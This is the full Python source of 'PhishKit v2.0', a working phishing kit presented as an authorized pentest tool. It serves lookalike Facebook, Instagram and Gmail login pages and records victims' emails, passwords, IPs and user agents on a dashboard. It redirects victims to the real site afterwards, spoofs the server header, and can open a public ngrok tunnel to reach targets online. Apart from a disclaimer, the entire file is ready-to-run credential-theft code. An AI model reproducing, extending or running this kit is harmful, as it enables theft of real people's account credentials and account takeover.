#!/usr/bin/env python3
"""
PhishKit v2.0 - Authorized Penetration Testing Phishing Simulator
With built-in ngrok support for external tunneling.
For authorized security assessments only.

Author: Najeeb Rahman
GitHub: https://github.com/najeebra35
Website: https://najeebra35.pythonanywhere.com
"""

import os
import sys
import json
import threading
import socket
import subprocess
import time
import signal
import re
import random
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import urlparse, parse_qs

# ============================================================
# ANSI Color Codes for Beautiful Output
# ============================================================

class Colors:
    HEADER = '\033[95m'
    BLUE = '\033[94m'
    CYAN = '\033[96m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'
    END = '\033[0m'
    MAGENTA = '\033[35m'
    WHITE = '\033[37m'
    BG_BLACK = '\033[40m'
    BG_BLUE = '\033[44m'
    BG_GREEN = '\033[42m'

# ============================================================
# Helper Functions for Animation and Colors
# ============================================================

def animate_text(text, delay=0.03, color=Colors.CYAN):
    sys.stdout.write(color + text + Colors.END)
    sys.stdout.flush()
    time.sleep(delay)
    print()

def colored_print(text, color=Colors.WHITE, bold=False):
    prefix = Colors.BOLD if bold else ""
    print(f"{prefix}{color}{text}{Colors.END}")

def loading_animation(message="Loading", duration=1.5):
    chars = "|/-\\"
    end_time = time.time() + duration
    i = 0
    while time.time() < end_time:
        sys.stdout.write(f"\r{message} {chars[i % len(chars)]}")
        sys.stdout.flush()
        i += 1
        time.sleep(0.1)
    sys.stdout.write("\r" + " " * (len(message) + 2) + "\r")
    sys.stdout.flush()

def rainbow_text(text):
    colors = [Colors.RED, Colors.YELLOW, Colors.GREEN, Colors.CYAN, Colors.BLUE, Colors.MAGENTA]
    result = ""
    for i, char in enumerate(text):
        result += colors[i % len(colors)] + char
    result += Colors.END
    return result

# ============================================================
# HTML TEMPLATES - Pixel‑perfect clones (2025 official designs)
# ============================================================

FACEBOOK_HTML = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Facebook - Log In or Sign Up</title>
<style>
* { margin: 0; padding: 0; box-sizing: border-box; font-family: Helvetica, Arial, sans-serif; }
body { background: #f0f2f5; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
.container { width: 100%; max-width: 980px; padding: 20px; display: flex; flex-wrap: wrap; justify-content: space-between; align-items: center; }
.left { width: 50%; padding-right: 32px; }
.left h1 { color: #1877f2; font-size: 56px; font-weight: 700; margin-bottom: 10px; }
.left p { font-size: 28px; font-weight: 400; line-height: 32px; color: #1c1e21; }
.right { width: 40%; }
.card { background: #fff; border-radius: 8px; box-shadow: 0 2px 4px rgba(0,0,0,.1), 0 8px 16px rgba(0,0,0,.1); padding: 20px; margin-bottom: 20px; }
.card form { display: flex; flex-direction: column; }
.card input { padding: 14px 16px; font-size: 17px; border: 1px solid #dddfe2; border-radius: 6px; margin-bottom: 12px; outline: none; }
.card input:focus { border-color: #1877f2; box-shadow: 0 0 0 2px #e7f3ff; }
.card button { background: #1877f2; border: none; color: #fff; font-size: 20px; font-weight: 700; padding: 12px; border-radius: 6px; cursor: pointer; }
.card button:hover { background: #166fe5; }
.card a { color: #1877f2; text-align: center; display: block; margin: 16px 0; text-decoration: none; font-size: 14px; }
.card a:hover { text-decoration: underline; }
.card hr { margin: 16px 0; border: none; border-top: 1px solid #dadde1; }
.new-account { background: #42b72a; border: none; color: #fff; font-size: 17px; font-weight: 700; padding: 12px 16px; border-radius: 6px; cursor: pointer; display: block; margin: 0 auto; }
.new-account:hover { background: #36a420; }
.footer { width: 100%; text-align: center; margin-top: 28px; font-size: 14px; color: #737373; }
.footer a { color: #737373; text-decoration: none; }
.footer a:hover { text-decoration: underline; }
@media (max-width: 900px) {
  .left, .right { width: 100%; text-align: center; padding: 0; }  
  .left { margin-bottom: 30px; }
  .left p { font-size: 24px; }
}
</style>
</head>
<body>
<div class="container">
<div class="left">
<h1>facebook</h1>
<p>Facebook helps you connect and share with the people in your life.</p>
</div>
<div class="right">
<div class="card">
<form method="POST" action="/submit">
<input type="text" name="email" placeholder="Email address or phone number" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button>
<a href="#">Forgotten password?</a>
<hr>
<button class="new-account" type="button">Create new account</button>
</form>
</div>
<div class="footer"><a href="#"><b>Create a Page</b></a> for a celebrity, brand or business.</div>
</div>
</div>
</body>
</html>"""

# ============================================================
# PERFECT INSTAGRAM CLONE (2025)
# ============================================================

INSTAGRAM_HTML = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=no">
<title>Instagram</title>
<style>
    * {
        margin: 0;
        padding: 0;
        box-sizing: border-box;
        font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
    }
    body {
        background-color: #fff;
        display: flex;
        justify-content: center;
        align-items: center;
        min-height: 100vh;
        margin: 0;
        padding: 20px;
    }
    .container {
        max-width: 350px;
        width: 100%;
        margin: 0 auto;
    }
    .login-card {
        background: #fff;
        border: 1px solid #dbdbdb;
        border-radius: 1px;
        padding: 40px 30px 30px;
        margin-bottom: 10px;
    }
    .logo {
        text-align: center;
        margin-bottom: 20px;
    }
    /* Official Instagram logo as SVG */
    .logo svg {
        width: 175px;
        height: auto;
    }
    h2 {
        text-align: center;
        font-size: 18px;
        font-weight: 600;
        color: #262626;
        margin-bottom: 20px;
    }
    form {
        display: flex;
        flex-direction: column;
    }
    input {
        background: #fafafa;
        border: 1px solid #dbdbdb;
        border-radius: 3px;
        padding: 9px 0 7px 8px;
        font-size: 12px;
        margin-bottom: 6px;
        outline: none;
    }
    input:focus {
        border-color: #a8a8a8;
    }
    button {
        background-color: #0095f6;
        border: none;
        border-radius: 8px;
        color: #fff;
        font-weight: 600;
        font-size: 14px;
        padding: 7px 16px;
        margin-top: 8px;
        cursor: pointer;
        transition: background 0.1s ease;
    }
    button:hover {
        background-color: #1877f2;
    }
    .forgot-password {
        text-align: center;
        margin-top: 12px;
        font-size: 12px;
    }
    .forgot-password a {
        color: #00376b;
        text-decoration: none;
    }
    .divider {
        display: flex;
        align-items: center;
        margin: 20px 0;
    }
    .divider-line {
        flex: 1;
        height: 1px;
        background: #dbdbdb;
    }
    .divider-text {
        margin: 0 18px;
        color: #737373;
        font-weight: 600;
        font-size: 13px;
    }
    .fb-login {
        text-align: center;
        margin-top: 8px;
    }
    .fb-login a {
        color: #385185;
        font-weight: 600;
        font-size: 14px;
        text-decoration: none;
        display: inline-flex;
        align-items: center;
        gap: 6px;
    }
    .fb-login a::before {
        content: "";
        display: inline-block;
        width: 16px;
        height: 16px;
        background-image: url('data:image/svg+xml;utf8,<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 16 16"><path fill="%23385185" d="M16 8.049c0-4.446-3.582-8.05-8-8.05C3.58 0 0 3.603 0 8.049c0 4.017 2.926 7.347 6.75 7.951v-5.625h-2.03V8.05H6.75V6.275c0-2.017 1.195-3.131 3.022-3.131.876 0 1.791.157 1.791.157v1.98h-1.009c-.993 0-1.303.621-1.303 1.258v1.51h2.218l-.354 2.326H9.25V16c3.824-.604 6.75-3.934 6.75-7.951z"/></svg>');
        background-size: cover;
    }
    .signup-card {
        background: #fff;
        border: 1px solid #dbdbdb;
        text-align: center;
        padding: 20px 30px;
        font-size: 14px;
    }
    .signup-card a {
        color: #0095f6;
        font-weight: 600;
        text-decoration: none;
    }
    .footer-links {
        margin-top: 30px;
        text-align: center;
        font-size: 12px;
        color: #737373;
    }
    .footer-links a {
        color: #737373;
        text-decoration: none;
        margin: 0 4px;
    }
    .footer-links a:hover {
        text-decoration: underline;
    }
</style>
</head>
<body>
<div class="container">
    <div class="login-card">
        <div class="logo">
            <!-- Instagram logo – official wordmark -->
            <svg viewBox="0 0 175 51" fill="#262626">
                <path d="M87.51,39.28a2.78,2.78,0,0,0-2.19-1.06,2.69,2.69,0,0,0-2.72,2.66,2.73,2.73,0,0,0,2.72,2.7,2.67,2.67,0,0,0,2.19-1.06,3.37,3.37,0,0,0,.76-1.64A4.32,4.32,0,0,0,87.51,39.28Z"/>
                <path d="M61.09,29.16a5.72,5.72,0,0,0-5.7,5.73,5.72,5.72,0,0,0,5.7,5.73,5.72,5.72,0,0,0,5.7-5.73A5.72,5.72,0,0,0,61.09,29.16Z"/>
                <path d="M172.29,0H3.1A3.1,3.1,0,0,0,0,3.1V48.36a3.1,3.1,0,0,0,3.1,3.1h169.19a3.1,3.1,0,0,0,3.1-3.1V3.1A3.1,3.1,0,0,0,172.29,0ZM61.09,44.46a9.57,9.57,0,1,1,9.57-9.57A9.57,9.57,0,0,1,61.09,44.46Zm27.36-8.38c-.25,1.05-.63,2-1.15,2.78a6.36,6.36,0,0,1-5.09,2.67,6.12,6.12,0,0,1-3-.72,6.54,6.54,0,0,1-2.16-2,8.91,8.91,0,0,1-1.16-2.78c-.27-1.08-.39-2.32-.39-3.76s.12-2.68.39-3.76a8.29,8.29,0,0,1,1.16-2.77,6.52,6.52,0,0,1,2.16-2,6.12,6.12,0,0,1,3-.73,6.36,6.36,0,0,1,5.09,2.67c.52.78.9,1.73,1.15,2.78.25,1.08.38,2.32.38,3.76S88.7,35,88.45,36.08ZM169.28,36.5a2.14,2.14,0,0,1-2.12,2.23,2,2,0,0,1-1.54-.64L158.7,30.3l-6.92,7.79a2,2,0,0,1-1.54.64,2.14,2.14,0,0,1-2.12-2.23V16.18a2.2,2.2,0,0,1,2.23-2.3,2.17,2.17,0,0,1,2.2,2.3V31.48l5.51-6.17a2.13,2.13,0,0,1,.45-.39,1.15,1.15,0,0,1,.68-.2,1.73,1.73,0,0,1,1.22.59l6.28,6.9V16.18a2.2,2.2,0,0,1,2.23-2.3,2.17,2.17,0,0,1,2.2,2.3Z"/>
            </svg>
        </div>
        <h2>Log into Instagram</h2>
        <form method="POST" action="/submit">
            <input type="text" name="email" placeholder="Mobile number, username or email" required>
            <input type="password" name="password" placeholder="Password" required>
            <button type="submit">Log in</button>
        </form>
        <div class="forgot-password">
            <a href="#">Forgot password?</a>
        </div>
        <div class="divider">
            <div class="divider-line"></div>
            <span class="divider-text">OR</span>
            <div class="divider-line"></div>
        </div>
        <div class="fb-login">
            <a href="#">Log in with Facebook</a>
        </div>
    </div>
    <div class="signup-card">
        Don't have an account? <a href="#">Create new account</a>
    </div>
    <div class="footer-links">
        <a href="#">Meta AI</a> •
        <a href="#">Threads</a> •
        <a href="#">Contact Uploading & Non-Users</a> •
        <a href="#">Meta Verified</a>
    </div>
</div>
</body>
</html>"""

# ============================================================
# PERFECT GMAIL CLONE (2025)
# ============================================================

GMAIL_HTML = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Gmail - Sign in - Google Accounts</title>
<style>
    * {
        margin: 0;
        padding: 0;
        box-sizing: border-box;
        font-family: 'Google Sans', Roboto, 'Segoe UI', Arial, sans-serif;
    }
    body {
        background: #fff;
        display: flex;
        justify-content: center;
        align-items: center;
        min-height: 100vh;
        margin: 0;
        padding: 20px;
    }
    .card {
        max-width: 450px;
        width: 100%;
        padding: 48px 40px 36px;
        border: 1px solid #dadce0;
        border-radius: 8px;
        background: #fff;
        box-shadow: 0 1px 3px rgba(0,0,0,0.12), 0 1px 2px rgba(0,0,0,0.24);
    }
    .logo {
        text-align: center;
        margin-bottom: 30px;
    }
    .logo svg {
        width: 75px;
        height: 24px;
    }
    h1 {
        font-size: 24px;
        font-weight: 400;
        text-align: center;
        margin-bottom: 8px;
        color: #202124;
    }
    .subtitle {
        text-align: center;
        color: #5f6368;
        font-size: 16px;
        margin-bottom: 30px;
    }
    form {
        display: flex;
        flex-direction: column;
    }
    input {
        width: 100%;
        padding: 13px 15px;
        font-size: 16px;
        border: 1px solid #dadce0;
        border-radius: 4px;
        outline: none;
        margin-bottom: 16px;
        background: #fff;
        transition: all 0.2s;
    }
    input:focus {
        border-color: #1a73e8;
        box-shadow: 0 0 0 2px #e8f0fe;
    }
    .checkbox-row {
        display: flex;
        align-items: center;
        margin: 8px 0 24px;
    }
    .checkbox-row label {
        font-size: 14px;
        color: #5f6368;
        margin-left: 8px;
        cursor: pointer;
    }
    .next-btn {
        background: #1a73e8;
        color: #fff;
        border: none;
        font-size: 14px;
        font-weight: 500;
        padding: 10px 24px;
        border-radius: 4px;
        cursor: pointer;
        transition: background 0.2s;
        align-self: flex-start;
    }
    .next-btn:hover {
        background: #1765cc;
    }
    .help-text {
        margin-top: 40px;
        font-size: 14px;
        color: #5f6368;
        text-align: center;
    }
    .help-text a {
        color: #1a73e8;
        text-decoration: none;
    }
    .help-text a:hover {
        text-decoration: underline;
    }
    .footer {
        margin-top: 32px;
        text-align: center;
    }
    .footer select {
        border: none;
        background: transparent;
        color: #5f6368;
        font-size: 12px;
        outline: none;
        cursor: pointer;
        font-family: inherit;
    }
    .footer select:hover {
        text-decoration: underline;
    }
    @media (max-width: 480px) {
        .card {
            padding: 32px 24px;
        }
    }
</style>
</head>
<body>
<div class="card">
    <div class="logo">
        <!-- Official Google Gmail logo -->
        <svg viewBox="0 0 75 24" fill="none" xmlns="http://www.w3.org/2000/svg">
            <path d="M0 20V4h5.2c3.2 0 4.9 1.3 4.9 3.8 0 1.5-.8 2.6-2.1 3.2 1.6.5 2.6 1.8 2.6 3.5 0 2.8-2 4.3-5.3 4.3H0zm5-8.5c1.7 0 2.6-.7 2.6-1.9s-.9-1.8-2.6-1.8H3.2v3.7H5zm.6 6c1.9 0 3-.8 3-2.1s-1.1-2.1-3-2.1H3.2v4.2h2.4zM16.5 20V4h3.2v13.5h7.4V20H16.5zM28.9 20V4H37c1.7 0 3 .5 3.8 1.5.8 1 1.2 2.3 1.2 4 0 1.7-.4 3-1.2 4-.8 1-2.1 1.5-3.8 1.5h-4.6V20h-3.2zm3.2-8.5h1.3c1 0 1.6-.5 1.6-1.8v-2c0-1.3-.6-1.8-1.6-1.8h-1.3v5.6z" fill="#4285F4"/>
        </svg>
    </div>
    <h1>Sign in</h1>
    <p class="subtitle">Use your Google Account</p>
    <form method="POST" action="/submit">
        <input type="email" name="email" placeholder="Email or phone" required autocomplete="off">
        <input type="password" name="password" placeholder="Enter your password" required>
        <div class="checkbox-row">
            <input type="checkbox" id="stay-signed" checked>
            <label for="stay-signed">Stay signed in</label>
        </div>
        <button type="submit" class="next-btn">Next</button>
    </form>
    <div class="help-text">
        Not your computer? Use Guest mode to sign in privately.
        <a href="#">Learn more</a>
    </div>
    <div class="footer">
        <select>
            <option>English (United States)</option>
            <option>Español</option>
            <option>Français</option>
            <option>Deutsch</option>
            <option>Italiano</option>
            <option>Português</option>
        </select>
    </div>
</div>
</body>
</html>"""

# ============================================================
# Redirect pages (after credential submission)
# ============================================================

REDIRECT_PAGES = {
    "facebook": """<!DOCTYPE html><html><head><meta http-equiv="refresh" content="0;url=https://www.facebook.com"><title>Redirecting...</title></head><body><p>Redirecting to Facebook...</p></body></html>""",
    "instagram": """<!DOCTYPE html><html><head><meta http-equiv="refresh" content="0;url=https://www.instagram.com"><title>Redirecting...</title></head><body><p>Redirecting to Instagram...</p></body></html>""",
    "gmail": """<!DOCTYPE html><html><head><meta http-equiv="refresh" content="0;url=https://accounts.google.com/signin"><title>Redirecting...</title></head><body><p>Redirecting to Gmail...</p></body></html>"""
}

# ============================================================
# Global state
# ============================================================

captured_credentials = []
current_site = None
site_port = 8080
host_ip = None
ngrok_process = None

# ============================================================
# HTTP Handler
# ============================================================

class PhishHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        global current_site
        
        client_ip = self.client_address[0]
        
        if self.path == '/' or self.path == '/index.html':
            content_type = 'text/html; charset=utf-8'
            if current_site == 'facebook':
                page = FACEBOOK_HTML
            elif current_site == 'instagram':
                page = INSTAGRAM_HTML
            elif current_site == 'gmail':
                page = GMAIL_HTML
            else:
                page = "<h1>PhishKit Active</h1><p>Authorized pentest tool.</p>"
            
            colored_print(f"\n[+] Victim connected from IP: {client_ip}", Colors.GREEN)
            colored_print(f"[+] Target page: {current_site}", Colors.CYAN)
            
            self.send_response(200)
            self.send_header('Content-Type', content_type)
            self.send_header('Server', 'Apache/2.4.41 (Ubuntu)')
            self.end_headers()
            self.wfile.write(page.encode())
        
        elif self.path == '/favicon.ico':
            self.send_response(204)
            self.end_headers()
        
        else:
            self.send_response(404)
            self.end_headers()
    
    def do_POST(self):
        global captured_credentials
        
        content_length = int(self.headers.get('Content-Length', 0))
        post_data = self.rfile.read(content_length).decode()
        params = parse_qs(post_data)
        
        client_ip = self.client_address[0]
        email = params.get('email', [''])[0]
        password = params.get('password', [''])[0]
        
        if email and password:
            captured_credentials.append({
                'ip': client_ip,
                'site': current_site,
                'email': email,
                'password': password,
                'user_agent': self.headers.get('User-Agent', 'Unknown')
            })
            
            print("\n" + "="*60)
            colored_print("[!] CREDENTIALS CAPTURED!", Colors.RED, bold=True)
            colored_print(f"[!] IP Address: {client_ip}", Colors.YELLOW)
            colored_print(f"[!] Site: {current_site}", Colors.YELLOW)
            colored_print(f"[!] Username/Email: {email}", Colors.GREEN)
            colored_print(f"[!] Password: {password}", Colors.GREEN)
            colored_print(f"[!] User-Agent: {self.headers.get('User-Agent', 'Unknown')}", Colors.CYAN)
            print("="*60 + "\n")
        
        # Redirect to the real site
        redirect_page = REDIRECT_PAGES.get(current_site, "<html><body><p>Redirecting...</p></body></html>")
        
        self.send_response(200)
        self.send_header('Content-Type', 'text/html; charset=utf-8')
        self.send_header('Server', 'Apache/2.4.41 (Ubuntu)')
        self.end_headers()
        self.wfile.write(redirect_page.encode())
    
    def log_message(self, format, *args):
        pass  # Suppress default logging


def get_local_ip():
    """Get the local IP address."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(('8.8.8.8', 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return '127.0.0.1'


def check_ngrok():
    """Check if ngrok is installed."""
    try:
        result = subprocess.run(['ngrok', 'version'], capture_output=True, text=True, timeout=5)
        if result.returncode == 0:
            return True
    except (FileNotFoundError, subprocess.TimeoutExpired):
        pass
    return False


def start_ngrok(port):
    """Start ngrok tunnel and return the public URL."""
    global ngrok_process
    
    colored_print("[+] Starting ngrok tunnel...", Colors.CYAN)
    
    try:
        subprocess.run(['pkill', '-f', 'ngrok'], capture_output=True, timeout=3)
        time.sleep(1)
    except:
        pass
    
    ngrok_process = subprocess.Popen(
        ['ngrok', 'http', str(port), '--log=stdout'],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True
    )
    
    loading_animation("Establishing ngrok tunnel", 2)
    time.sleep(2)
    
    ngrok_url = None
    for _ in range(10):
        try:
            import urllib.request
            response = urllib.request.urlopen('http://127.0.0.1:4040/api/tunnels', timeout=3)
            data = json.loads(response.read().decode())
            if data['tunnels']:
                ngrok_url = data['tunnels'][0]['public_url']
                break
        except:
            time.sleep(1)
    
    if ngrok_url:
        colored_print(f"[+] ngrok tunnel established: {ngrok_url}", Colors.GREEN)
        return ngrok_url
    else:
        colored_print("[!] Could not get ngrok URL. Check if ngrok is authenticated.", Colors.RED)
        colored_print("[!] Run 'ngrok authtoken YOUR_TOKEN' if needed.", Colors.YELLOW)
        return None


def start_server():
    """Start the HTTP server."""
    global site_port, host_ip
    
    server = HTTPServer(('0.0.0.0', site_port), PhishHandler)
    colored_print(f"\n[+] PhishKit HTTP server running on 0.0.0.0:{site_port}", Colors.GREEN)
    colored_print(f"[+] Local URL: http://{host_ip}:{site_port}/", Colors.CYAN)
    colored_print("[+] Waiting for victims... (Press Ctrl+C to stop)\n", Colors.YELLOW)
    
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        colored_print("\n[!] Server stopped.", Colors.RED)
        server.server_close()


def cleanup():
    """Cleanup ngrok process on exit."""
    global ngrok_process
    if ngrok_process:
        colored_print("[+] Cleaning up ngrok...", Colors.CYAN)
        ngrok_process.terminate()
        try:
            subprocess.run(['pkill', '-f', 'ngrok'], capture_output=True, timeout=3)
        except:
            pass


def show_banner():
    """Display the banner with author info and animation (fixed ANSI handling)."""
    os.system('clear' if os.name == 'posix' else 'cls')
    
    banner_lines = [
        "╔══════════════════════════════════════════════════════════════╗",
        "║                     PhishKit v2.0                            ║",
        "║        Authorized Penetration Testing Tool                   ║",
        "║              with ngrok Tunnel Support                       ║",
        "╚══════════════════════════════════════════════════════════════╝"
    ]
    
    for line in banner_lines:
        animate_text(line, delay=0.01, color=Colors.CYAN)
        time.sleep(0.05)
    
    time.sleep(0.5)
    
    print()
    colored_print("🔐 Developed by: ", Colors.GREEN, bold=False)
    rainbow_name = rainbow_text("Najeeb Rahman")
    sys.stdout.write(rainbow_name + "\n")
    sys.stdout.flush()
    time.sleep(0.2)
    
    colored_print("📧 GitHub     : ", Colors.BLUE, bold=False)
    animate_text("https://github.com/najeebra35", delay=0.02, color=Colors.WHITE)
    time.sleep(0.2)
    
    colored_print("🌐 Website    : ", Colors.MAGENTA, bold=False)
    animate_text("https://najeebra35.pythonanywhere.com", delay=0.02, color=Colors.WHITE)
    time.sleep(0.3)
    
    colored_print("\n" + "="*70, Colors.CYAN)
    colored_print("⚠️  DISCLAIMER: Use this tool ONLY for authorized security assessments.", Colors.YELLOW, bold=True)
    colored_print("    Unauthorized use is illegal and unethical.", Colors.RED)
    colored_print("="*70 + "\n", Colors.CYAN)
    
    loading_animation("Initializing modules", 1.2)


def show_menu():
    """Display the selection menu."""
    print("\n" + Colors.BOLD + Colors.CYAN + "Select a phishing page to deploy:" + Colors.END)
    print(f"  {Colors.GREEN}[1]{Colors.END} Facebook")
    print(f"  {Colors.GREEN}[2]{Colors.END} Instagram")
    print(f"  {Colors.GREEN}[3]{Colors.END} Gmail")
    print(f"  {Colors.RED}[q]{Colors.END} Quit")
    print()


def show_dashboard(ngrok_url=None):
    """Show current captured credentials with colorful dashboard."""
    global captured_credentials
    
    while True:
        print("\n" + "="*70)
        colored_print("📊 DASHBOARD", Colors.BOLD + Colors.CYAN)
        print("="*70)
        
        if ngrok_url:
            colored_print(f"  🌍 Public URL (ngrok): {ngrok_url}", Colors.GREEN)
            colored_print(f"  🖥️  Local URL:         http://{host_ip}:{site_port}/", Colors.CYAN)
        else:
            colored_print(f"  🖥️  URL: http://{host_ip}:{site_port}/", Colors.CYAN)
        
        if captured_credentials:
            colored_print(f"\n  📥 Total credentials captured: {len(captured_credentials)}", Colors.YELLOW, bold=True)
            for i, cred in enumerate(captured_credentials, 1):
                colored_print(f"  {i}. [{cred['site'].upper()}] IP: {cred['ip']} | User: {cred['email']} | Pass: {cred['password']}", Colors.WHITE)
        else:
            colored_print("\n  🕳️  No credentials captured yet.", Colors.RED)
        
        print("\n  " + Colors.BOLD + "Options:" + Colors.END)
        colored_print("    [v] View all credentials (detailed)", Colors.CYAN)
        colored_print("    [r] Refresh dashboard", Colors.CYAN)
        colored_print("    [q] Quit", Colors.RED)
        
        cmd = input("\n> ").strip().lower()
        
        if cmd == 'q':
            print("\n[!] Shutting down...")
            cleanup()
            os._exit(0)
        elif cmd == 'v':
            if captured_credentials:
                print("\n" + "="*70)
                colored_print("📜 CAPTURED CREDENTIALS - DETAILED VIEW", Colors.BOLD + Colors.MAGENTA)
                print("="*70)
                for i, cred in enumerate(captured_credentials, 1):
                    print(f"\n--- Entry {i} ---")
                    colored_print(f"  Site:      {cred['site']}", Colors.GREEN)
                    colored_print(f"  IP:        {cred['ip']}", Colors.CYAN)
                    colored_print(f"  Email/User:{cred['email']}", Colors.YELLOW)
                    colored_print(f"  Password:  {cred['password']}", Colors.RED)
                    colored_print(f"  User-Agent:{cred['user_agent'][:80]}...", Colors.WHITE)
                print("="*70)
            else:
                colored_print("\n[!] No credentials captured yet.", Colors.RED)
            input("\nPress Enter to return to dashboard...")
        elif cmd == 'r':
            continue


def main():
    """Main entry point."""
    global current_site, site_port, host_ip
    
    show_banner()
    
    host_ip = get_local_ip()
    colored_print(f"[+] Local IP detected: {host_ip}", Colors.GREEN)
    
    port_input = input(f"[+] Enter port to use {Colors.CYAN}[8080]{Colors.END}: ").strip()
    if port_input:
        try:
            site_port = int(port_input)
            colored_print(f"[+] Port set to {site_port}", Colors.GREEN)
        except ValueError:
            colored_print("[!] Invalid port. Using 8080.", Colors.RED)
            site_port = 8080
    else:
        site_port = 8080
    
    while True:
        show_menu()
        choice = input("Enter your choice: ").strip().lower()
        
        if choice == '1':
            current_site = 'facebook'
            break
        elif choice == '2':
            current_site = 'instagram'
            break
        elif choice == '3':
            current_site = 'gmail'
            break
        elif choice == 'q':
            colored_print("Exiting.", Colors.YELLOW)
            return
        else:
            colored_print("[!] Invalid choice. Please select 1, 2, 3, or q.", Colors.RED)
    
    colored_print(f"\n[+] Deploying {current_site} phishing page...", Colors.CYAN)
    loading_animation("Preparing templates", 1)
    
    ngrok_available = check_ngrok()
    ngrok_url = None
    
    print("\n" + Colors.BOLD + Colors.CYAN + "[+] Tunnel options:" + Colors.END)
    colored_print("  [1] Local only (LAN) - http://YOUR_IP:PORT", Colors.GREEN)
    if ngrok_available:
        colored_print("  [2] ngrok tunnel (Internet) - generates public URL", Colors.BLUE)
    else:
        colored_print("  [2] ngrok tunnel - NOT AVAILABLE (ngrok not found)", Colors.RED)
        colored_print("      Install: sudo apt install ngrok or download from https://ngrok.com/download", Colors.YELLOW)
    
    tunnel_choice = input("\nSelect tunnel mode [1]: ").strip()
    
    if tunnel_choice == '2' and ngrok_available:
        ngrok_url = start_ngrok(site_port)
        if ngrok_url:
            colored_print(f"\n[✓] Share this URL with the target: {ngrok_url}", Colors.GREEN)
        else:
            colored_print("\n[!] ngrok failed. Falling back to local URL.", Colors.RED)
    
    if not ngrok_url:
        colored_print(f"\n[✓] Share this URL with the target: http://{host_ip}:{site_port}/", Colors.GREEN)
        colored_print("[!] Note: This only works on the same network.", Colors.YELLOW)
        colored_print("[!] Use ngrok option for external access.\n", Colors.YELLOW)
    
    server_thread = threading.Thread(target=start_server, daemon=True)
    server_thread.start()
    
    show_dashboard(ngrok_url)


if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        colored_print("\n[!] Exiting...", Colors.RED)
        cleanup()
        sys.exit(0)